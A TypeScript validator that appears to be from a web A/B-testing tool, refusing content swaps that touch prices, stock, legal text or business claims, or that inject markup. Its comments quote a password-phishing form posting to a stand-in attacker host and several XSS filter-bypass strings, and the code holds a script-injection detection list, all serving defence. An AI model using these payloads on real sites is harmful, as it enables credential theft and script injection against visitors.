/**
 * WHAT A SWAP MAY NEVER CHANGE.
 *
 * `docs/DESIGN.md` §10c.8, verbatim: "never swap anything that changes price,
 * stock, legal text, or a claim about the business."
 *
 * That sentence is the single most dangerous thing about this feature. Every
 * other risk here is cosmetic; this one is a shop showing one person a price it
 * will not honour, or a lead-gen site telling somebody it is licensed when it
 * is not. So the refusal runs ON THE SERVER, before a row exists — a check that
 * lives in the browser is a suggestion, and the tag's plan is compiled from
 * rows rather than from what a form posted.
 *
 * ---------------------------------------------------------------------------
 * IT IS A HEURISTIC, AND IT ERRS TOWARDS REFUSING
 * ---------------------------------------------------------------------------
 * We cannot read a page's meaning, so this reads the two things the owner
 * typed: the SELECTOR and the REPLACEMENT. It will refuse changes that were
 * perfectly innocent — a headline that happens to contain the word "free", a
 * button on an element somebody called `.price-cta`. That is the correct way
 * round. The cost of a false refusal is one sentence explaining it and an
 * owner picking a different element; the cost of a false allow is a live site
 * quoting a number nobody approved.
 *
 * Every refusal returns the OWNER'S SENTENCE, never a code. A person who is
 * told "no" and not told why will try again with the same thing.
 *
 * ---------------------------------------------------------------------------
 * TWO RULES IN ONE FILE, AND THEY ARE NOT THE SAME KIND OF RULE
 * ---------------------------------------------------------------------------
 * The BUSINESS refusals below (price, stock, legal text, claims) are a product
 * rule. They are a heuristic, they err towards refusing, and a false refusal
 * costs one sentence.
 *
 * The STRUCTURAL refusals are a security boundary, and they are an ALLOWLIST.
 * Until 2026-08-28 they were seven regexes looking for badness, and a review
 * demonstrated five bypasses at runtime against that list — including one that
 * needed no bypass at all, because nobody had thought to name `<form>`:
 *
 *     <form action="//evil.example"><input name=pw type=password>
 *
 * That is not "a visitor sees different words". That is the login form of
 * [removed when published: a note that named a real site or a private business detail]
 * somewhere else, on a page the real owner never touched. The old comment here
 * said this file "is not a security boundary against a hostile owner — an owner
 * [removed when published: a note that named a real site or a private business detail]
 * WHOEVER TAKES OVER AN OWNER ACCOUNT. A swap plan is compiled into
 * `/tracker.js` and executed in the browsers of that site's visitors, so a
 * stolen session is a foothold on every page of the site.
 *
 * So the structural half names what is ALLOWED and refuses the rest:
 *
 *   html    seven inline-formatting tags, and a short attribute list per tag
 *   href    https, http, mailto, tel, sms, or a relative address — judged AFTER
 *   image   decoding HTML entities and removing tab, newline and return,
 *           because the browser decodes and the URL parser strips
 *   class    letters, digits, dashes, underscores and spaces
 *   text     escaped by the tag, but see the SELECTOR rule below
 *   every    a selector that names <style>, <script>, <link>, <meta>, <base>
 *   kind     or the page head is refused for EVERY kind, `text` included:
 *            `escapeText` escapes & < > " and CSS needs none of them, so
 *            `body{display:none}` in a <style> is a stylesheet, not words.
 *
 * The list of allowed things is short because the feature is small. Anything
 * that is not on it is refused, including the thing nobody has thought of yet —
 * which is the whole difference between this and what it replaced.
 */

export interface SwapDraft {
  readonly name: string;
  readonly elementSelector: string;
  readonly changeKind: string;
  readonly changeValue: string;
}

export interface Refusal {
  /** What the owner reads. One sentence, plain, and it names the offending bit. */
  readonly because: string;
  /** Which field to point at in the room. */
  readonly field: 'element' | 'change' | 'audience';
}

/**
 * [removed when published: a note that named a real site or a private business detail]
 *
 * A bare number is NOT enough — "Join 4000 people" is not a price. What marks a
 * price is a currency mark or code beside a number, or a decimal amount with
 * two places, which is what almost every price on the web looks like.
 */
const MONEY = [
  /[$€£¥₹﷼]\s?\d/,
  /\d\s?[$€£¥₹﷼]/,
  /\b(?:usd|eur|gbp|aed|sar|inr|jpy|cad|aud|chf|sgd)\b\s?\d/i,
  /\d\s?\b(?:usd|eur|gbp|aed|sar|inr|jpy|cad|aud|chf|sgd)\b/i,
  /\b\d+[.,]\d{2}\b/,
  /\b\d+\s?%\s?(?:off|discount)\b/i,
];

/**
 * Elements that ARE the price, the stock level or the legal text, by the name
 * their own developer gave them. Matched on the selector the owner typed, so a
 * `.product-price` is refused before anybody has to read the page.
 */
const RESERVED_SELECTOR =
  /(^|[^a-z])(price|prices|pricing|amount|cost|total|subtotal|checkout|cart|stock|instock|inventory|availability|qty|quantity|terms|legal|privacy|policy|refund|warranty|guarantee|disclaimer|licen[cs]e)([^a-z]|$)/i;

/**
 * Claims about the business. Refused wherever they appear in a replacement.
 *
 * These are not banned WORDS — they are banned CLAIMS, which is why each entry
 * is a phrase rather than a keyword. "Free" on its own is ordinary marketing;
 * "free shipping" is a promise about fulfilment that a swap must not invent.
 */
const CLAIMS: ReadonlyArray<readonly [RegExp, string]> = [
  [/\bin stock\b/i, 'whether something is in stock'],
  [/\bout of stock\b/i, 'whether something is in stock'],
  [/\bsold out\b/i, 'whether something is in stock'],
  [/\blow stock\b/i, 'whether something is in stock'],
  [/\b(?:only )?\d+ left\b/i, 'how many are left'],
  [/\bfree (?:shipping|delivery|returns?)\b/i, 'what shipping costs'],
  [/\bnext[- ]day delivery\b/i, 'when something arrives'],
  [/\bmoney[- ]back\b/i, 'a refund promise'],
  [/\b\d+[- ]day (?:refund|returns?|guarantee|trial)\b/i, 'a refund or trial promise'],
  [/\bno[- ]questions[- ]asked\b/i, 'a refund promise'],
  [/\blifetime (?:guarantee|warranty)\b/i, 'a warranty'],
  [/\b(?:fda|ce|iso|gdpr|hipaa|pci)[- ]?(?:approved|certified|compliant)\b/i, 'a certification'],
  [/\b(?:licen[cs]ed|certified|accredited|insured|regulated)\b/i, 'a licence or accreditation'],
  [/\bguarantee(?:d)?\b/i, 'a guarantee'],
  [/\bterms (?:and|&) conditions\b/i, 'legal text'],
  [/\bprivacy policy\b/i, 'legal text'],
  [/\brefund policy\b/i, 'legal text'],
];

/**
 * KEPT, AND DELIBERATELY NOT THE DEFENCE.
 *
 * Every pattern here is also refused by the allowlists below, for the kinds
 * those allowlists cover. It stays for two reasons: it gives the owner the
 * clearest possible sentence for the commonest mistake, and it is the only
 * structural check that runs on the `text` kind, where the value is escaped
 * rather than parsed. Nothing depends on this list being complete — that was
 * the bug.
 */
const EXECUTABLE = [
  /<\s*script/i,
  /<\s*iframe/i,
  /<\s*object/i,
  /<\s*embed/i,
  /\bon[a-z]+\s*=/i,
  /javascript\s*:/i,
  /\bdata:text\/html/i,
];

// ---------------------------------------------------------------------------
// THE STRUCTURAL ALLOWLISTS
// ---------------------------------------------------------------------------

/**
 * Elements whose innerHTML is NOT read as words by the browser.
 *
 * `swap.ts` hands every change to dom-mutator as `innerHTML` — escaped for
 * `text`, raw for `html`. Escaping is the wrong tool when the parse context is
 * not markup: inside `<style>` the browser reads CSS, inside `<script>` it
 * reads JavaScript, and neither needs a single one of the four characters
 * `escapeText` escapes. So the TARGET is refused rather than the value.
 *
 * The head elements are here for the same reason with a different ending:
 * `<meta http-equiv=refresh>` navigates, `<base>` re-points every relative URL
 * on the page, `<link rel=stylesheet>` fetches.
 */
const NEVER_TARGET = new Set([
  'style',
  'script',
  'link',
  'meta',
  'base',
  'title',
  'head',
  'html',
  'noscript',
  'template',
  'iframe',
  'object',
  'embed',
]);

/**
 * The element NAMES a selector asks for — its type selectors, and only those.
 *
 * `.nav-link`, `.style-guide` and `#page-title` are ordinary things to call an
 * [removed when published: a note that named a real site or a private business detail]
 * around. A type selector is an identifier at the start of a compound: at the
 * start of the string, or after a combinator, a comma, or the `(` of `:is()`
 * and `:not()`. Attribute values and quoted strings are blanked first, because
 * `[data-x="head style"]` is data, not a selector.
 *
 * THIS CANNOT BE COMPLETE AND IS NOT CLAIMED TO BE. `*`, `[data-styled]` and a
 * bare class can each match a `<style>` element without naming it, so the tag
 * carries a second guard at apply time (`packages/tracker/src/swap.ts`) that
 * refuses those elements whatever the selector said. This is the half that can
 * give the owner a sentence; that is the half that cannot be talked around.
 */
function targetedTypeNames(selector: string): string[] {
  const flat = selector.replace(/\[[^\]]*\]/g, '[]').replace(/"[^"]*"|'[^']*'/g, '""');
  const found: string[] = [];
  const re = /(^|[\s>+~,(|])([a-zA-Z][a-zA-Z0-9-]*)/g;
  let m: RegExpExecArray | null = re.exec(flat);
  while (m !== null) {
    found.push((m[2] ?? '').toLowerCase());
    m = re.exec(flat);
  }
  return found;
}

/**
 * The ASCII characters a NAMED html entity can produce.
 *
 * There is no named entity for a letter or a digit, so numeric references plus
 * this table decode every ASCII character somebody could hide a scheme behind —
 * `javascript&colon;alert(1)` and `java&Tab;script:` being the two that matter.
 * Matched case-insensitively, which can only ever over-decode.
 */
const NAMED_ENTITY: Readonly<Record<string, string>> = {
  amp: '&',
  apos: "'",
  ast: '*',
  bsol: '\\',
  colon: ':',
  comma: ',',
  commat: '@',
  dollar: '$',
  equals: '=',
  excl: '!',
  grave: '`',
  gt: '>',
  hat: '^',
  lcub: '{',
  lowbar: '_',
  lpar: '(',
  lsqb: '[',
  lt: '<',
  midast: '*',
  nbsp: ' ',
  newline: '\n',
  num: '#',
  percnt: '%',
  period: '.',
  plus: '+',
  quest: '?',
  quot: '"',
  rcub: '}',
  rpar: ')',
  rsqb: ']',
  semi: ';',
  sol: '/',
  tab: '\t',
  tilde: '~',
  verbar: '|',
  vert: '|',
};

/**
 * One pass, like the HTML parser does — and the trailing semicolon is optional,
 * like it is for a numeric reference in an attribute value.
 *
 * Deliberately NOT recursive: `&amp;#58;` decodes to the literal `&#58;` in a
 * real attribute and must decode to the same thing here, or we would refuse
 * something the browser treats as an ordinary path.
 */
function decodeEntities(value: string): string {
  return value.replace(
    /&(?:#(\d+)|#[xX]([0-9a-fA-F]+)|([a-zA-Z][a-zA-Z0-9]*));?/g,
    (whole: string, dec: string | undefined, hex: string | undefined, name: string | undefined): string => {
      if (dec !== undefined || hex !== undefined) {
        const code = dec !== undefined ? parseInt(dec, 10) : parseInt(hex as string, 16);
        if (!Number.isFinite(code) || code < 0 || code > 0x10ffff) return whole;
        // A lone surrogate throws; a browser renders the replacement character,
        // and either way it is not a scheme.
        if (code >= 0xd800 && code <= 0xdfff) return '�';
        return String.fromCodePoint(code);
      }
      const mapped = NAMED_ENTITY[(name ?? '').toLowerCase()];
      return mapped === undefined ? whole : mapped;
    },
  );
}

/** Addresses a swap may point at. Everything else, named or not, is refused. */
/**
 * WHAT AN OWNER MAY POINT A SWAPPED LINK AT.
 *
 * `tel` and `sms` were added on the owner's instruction, 2026-08-28. They earn
 * their place rather than being waved through: lead-gen sites are half the
 * stated audience of this product, and swapping a call-to-action to a
 * click-to-call is one of the most ordinary things such a site would want.
 *
 * They are also SAFE IN A WAY THE REFUSED SCHEMES ARE NOT, which is the whole
 * distinction this set encodes. `javascript:`, `data:`, `vbscript:`, `file:`
 * and `blob:` all hand the holder of an owner's session a way to RUN something
 * in a visitor's browser, on a page the real owner never touched. `tel:` and
 * `sms:` hand the visitor's own device a phone number. The worst a hostile one
 * can do is dial the wrong number — bad, and not a foothold.
 *
 * The list stays an ALLOWLIST for the reason the whole file was rewritten: the
 * previous design pattern-matched for badness, and `<form action="//evil">`
 * with a password field walked straight through it while needing no bypass at
 * all. Adding a scheme here is a decision somebody makes; forgetting to ban one
 * is not.
 */
const ALLOWED_SCHEMES = new Set(['http', 'https', 'mailto', 'tel', 'sms']);

/**
 * The scheme this address would actually resolve to, or null when it is one we
 * allow — or has no scheme at all, which is a relative address.
 *
 * DECODE FIRST, THEN JUDGE. That is the whole fix, and it defeats two of the
 * demonstrated bypasses at once: `&#106;avascript:` was read literally by the
 * old regex and as `javascript:` by the parser, and `java\tscript:` kept its tab
 * for the regex and lost it to the URL parser. Neither survives being decoded
 * and flattened before anybody looks at the scheme.
 *
 * Removing every character below 0x21 is WIDER than the URL parser's own rule
 * (which strips tab, LF and CR anywhere and trims leading C0-and-space). Wider
 * is the safe direction: it can only turn something into a scheme we then
 * refuse, never turn a refused scheme into an allowed one.
 */
function badScheme(raw: string): string | null {
  const flat = decodeEntities(raw).replace(/[\u0000-\u0020\u007f]/g, '');
  const colon = flat.indexOf(':');
  if (colon === -1) return null;
  const stop = /[/?#]/.exec(flat);
  if (stop && stop.index < colon) return null;
  const scheme = flat.slice(0, colon).toLowerCase();
  if (ALLOWED_SCHEMES.has(scheme)) return null;
  return scheme === '' ? flat.slice(0, 40) : scheme;
}

/**
 * The markup a swap may contain. Inline formatting, and nothing structural.
 *
 * DESIGN.md's reason for allowing `html` at all is "a headline is often wrapped
 * in a span" — so this is that, plus a link, and nothing else. No `style`
 * attribute (a fixed, full-viewport span is a click-jacking overlay), no `id`
 * (it can shadow an element the page's own code looks up), no `data-*`.
 */
const HTML_ALLOWED: Readonly<Record<string, readonly string[]>> = {
  a: ['class', 'href', 'rel', 'target', 'title'],
  b: ['class'],
  br: [],
  em: ['class'],
  i: ['class'],
  span: ['class'],
  strong: ['class'],
};

const INLINE_TAGS = 'bold, italic, a span, a line break and a link';

/** A short, safe echo of the offending bit — the owner has to see what we mean. */
function quoteBit(value: string): string {
  const one = value.replace(/\s+/g, ' ').trim();
  return one.length > 60 ? one.slice(0, 57) + '…' : one;
}

function refuseAddress(scheme: string): Refusal {
  return {
    field: 'change',
    because:
      `That address starts with “${quoteBit(scheme)}”, and a swap may only point at an ordinary web ` +
      'address — https, http, mailto, tel, sms, or a path on your own site. Anything else can run something in the ' +
      'browser of a person reading your page.',
  };
}

/**
 * Walk the markup and refuse anything not on the allowlist.
 *
 * A hand-written walk rather than a regex sweep, because a regex sweep is what
 * this replaces. It is deliberately strict about what it cannot read: a `<` that
 * does not begin an allowed tag, an unterminated tag, an attribute with no name.
 * When it cannot be sure what the browser would build, it refuses.
 */
function refuseHtml(value: string): Refusal | null {
  const notMarkup = (bit: string): Refusal => ({
    field: 'change',
    because:
      `A swap may only put plain formatting inside your page — ${INLINE_TAGS}. “${quoteBit(bit)}” is ` +
      'not one of those, so it was not saved. To show a less-than sign as text, write it as &lt;.',
  });

  let i = 0;
  while (i < value.length) {
    const lt = value.indexOf('<', i);
    if (lt === -1) return null;
    i = lt + 1;
    const closing = value.charAt(i) === '/';
    if (closing) i += 1;
    const nameFrom = i;
    while (i < value.length && /[a-zA-Z0-9]/.test(value.charAt(i))) i += 1;
    const name = value.slice(nameFrom, i).toLowerCase();
    if (name === '') return notMarkup(value.slice(lt, lt + 24));
    if (!Object.prototype.hasOwnProperty.call(HTML_ALLOWED, name)) {
      return notMarkup('<' + name + '>');
    }
    const attrs: readonly string[] = HTML_ALLOWED[name] ?? [];

    if (closing) {
      while (i < value.length && /\s/.test(value.charAt(i))) i += 1;
      if (value.charAt(i) !== '>') return notMarkup(value.slice(lt, lt + 24));
      i += 1;
      continue;
    }

    for (;;) {
      while (i < value.length && /\s/.test(value.charAt(i))) i += 1;
      if (i >= value.length) return notMarkup(value.slice(lt, lt + 24));
      const ch = value.charAt(i);
      if (ch === '>') {
        i += 1;
        break;
      }
      if (ch === '/' && value.charAt(i + 1) === '>') {
        i += 2;
        break;
      }
      const attrFrom = i;
      while (i < value.length && !/[\s/>=]/.test(value.charAt(i))) i += 1;
      const attr = value.slice(attrFrom, i).toLowerCase();
      if (attr === '') return notMarkup(value.slice(lt, lt + 24));
      if (attrs.indexOf(attr) === -1) {
        return {
          field: 'change',
          because:
            `A swap may not set “${quoteBit(attr)}” on a <${name}>. The only things it can set there are ` +
            (attrs.length === 0 ? 'nothing at all' : attrs.join(', ')) +
            ' — anything else changes what the page does rather than what it says.',
        };
      }
      while (i < value.length && /\s/.test(value.charAt(i))) i += 1;
      let attrValue = '';
      if (value.charAt(i) === '=') {
        i += 1;
        while (i < value.length && /\s/.test(value.charAt(i))) i += 1;
        const quote = value.charAt(i);
        if (quote === '"' || quote === "'") {
          const end = value.indexOf(quote, i + 1);
          if (end === -1) return notMarkup(value.slice(lt, lt + 24));
          attrValue = value.slice(i + 1, end);
          i = end + 1;
        } else {
          const from = i;
          while (i < value.length && !/[\s>]/.test(value.charAt(i))) i += 1;
          attrValue = value.slice(from, i);
        }
      }
      if (attr === 'href') {
        const scheme = badScheme(attrValue);
        if (scheme !== null) return refuseAddress(scheme);
      }
    }
  }
  return null;
}

/** A class attribute holds class names. This is what a class name is made of. */
const CLASS_VALUE = /^[A-Za-z0-9_\- ]*$/;

/**
 * The five kinds, named here as well as in the type.
 *
 * A `change_kind` the type system knows about is not the same as a
 * `change_kind` in the TABLE: this check also runs at compile time, over rows
 * that may never have passed through a route. A kind nobody named would reach
 * `attributeFor()` in the tag, fall through its `if`s and be written as a
 * `class` — a value validated as one thing, applied as another.
 */
const ALLOWED_KINDS = new Set(['text', 'html', 'href', 'image', 'class']);

/** Refuse, or null. The FIRST reason wins — a person fixes one thing at a time. */
export function refuseSwap(draft: SwapDraft): Refusal | null {
  const selector = draft.elementSelector ?? '';
  const kind = draft.changeKind ?? '';
  const value = draft.changeValue ?? '';

  const reserved = RESERVED_SELECTOR.exec(selector);
  if (reserved) {
    return {
      field: 'element',
      because:
        `That element is called “${reserved[2]}”, and Convertlyft will not change anything that carries a price, a stock ` +
        'level or legal wording — not even when the change looks harmless. Point the swap at a different element.',
    };
  }

  const targeted = targetedTypeNames(selector).find((n) => NEVER_TARGET.has(n));
  if (targeted) {
    return {
      field: 'element',
      because:
        `That selector points at a <${targeted}> element, and what a browser reads inside one of those is not ` +
        'words — it is styling, script, or an instruction about the page itself. Point the swap at the part ' +
        'of the page a visitor actually reads.',
    };
  }

  for (const pattern of EXECUTABLE) {
    if (pattern.test(value)) {
      return {
        field: 'change',
        because:
          'That replacement contains something that would run code on your page rather than show words on it. ' +
          'A swap may change what a page says; it may not change what a page does.',
      };
    }
  }

  if (!ALLOWED_KINDS.has(kind)) {
    return {
      field: 'change',
      because:
        `A swap can change the words in an element, its markup, a link, an image or a class, and “${quoteBit(kind)}” ` +
        'is none of those. Nothing has been put on your site.',
    };
  }

  if (kind === 'html') {
    const markup = refuseHtml(value);
    if (markup) return markup;
  }

  if (kind === 'href' || kind === 'image') {
    const scheme = badScheme(value);
    if (scheme !== null) return refuseAddress(scheme);
  }

  if (kind === 'class' && !CLASS_VALUE.test(value)) {
    return {
      field: 'change',
      because:
        `“${quoteBit(value)}” is not a class name. A class can only be letters, numbers, dashes and ` +
        'underscores, and a swap may set nothing else on that attribute.',
    };
  }

  for (const pattern of MONEY) {
    if (pattern.test(value)) {
      return {
        field: 'change',
        because:
          'That replacement looks like a price. Convertlyft will not put a number on your site that your checkout ' +
          'has not agreed to — showing one person a price and charging another is the one thing this tool refuses to do.',
      };
    }
  }

  for (const [pattern, what] of CLAIMS) {
    if (pattern.test(value)) {
      return {
        field: 'change',
        because:
          `That replacement makes a claim about ${what}. A swap can change how you say something; it cannot make a ` +
          'promise on your behalf that only you can keep.',
      };
    }
  }

  return null;
}

/**
 * The refusals as a list the room can print BEFORE anybody types anything.
 *
 * A rule you find out about by being refused is a rule you experience as the
 * product being difficult. The same rule printed up front is the product being
 * careful, which is what it is.
 */
export const SWAP_REFUSAL_NOTES: readonly string[] = [
  'Anything that shows a price, or looks like one.',
  'Anything about stock — in stock, sold out, how many are left.',
  'Legal wording: terms, privacy, refunds, warranties, licences.',
  'Promises on your behalf: free shipping, money-back, certified, guaranteed.',
  'Anything that would run code on the page rather than show words on it.',
  `Markup beyond plain formatting — a swap may use ${INLINE_TAGS}, and nothing else.`,
  'Links and images that are not an ordinary address: https, http, mailto, tel, sms, or a path on your own site.',
  'Anything aimed at a part of the page nobody reads — a stylesheet, a script, or the page head.',
];
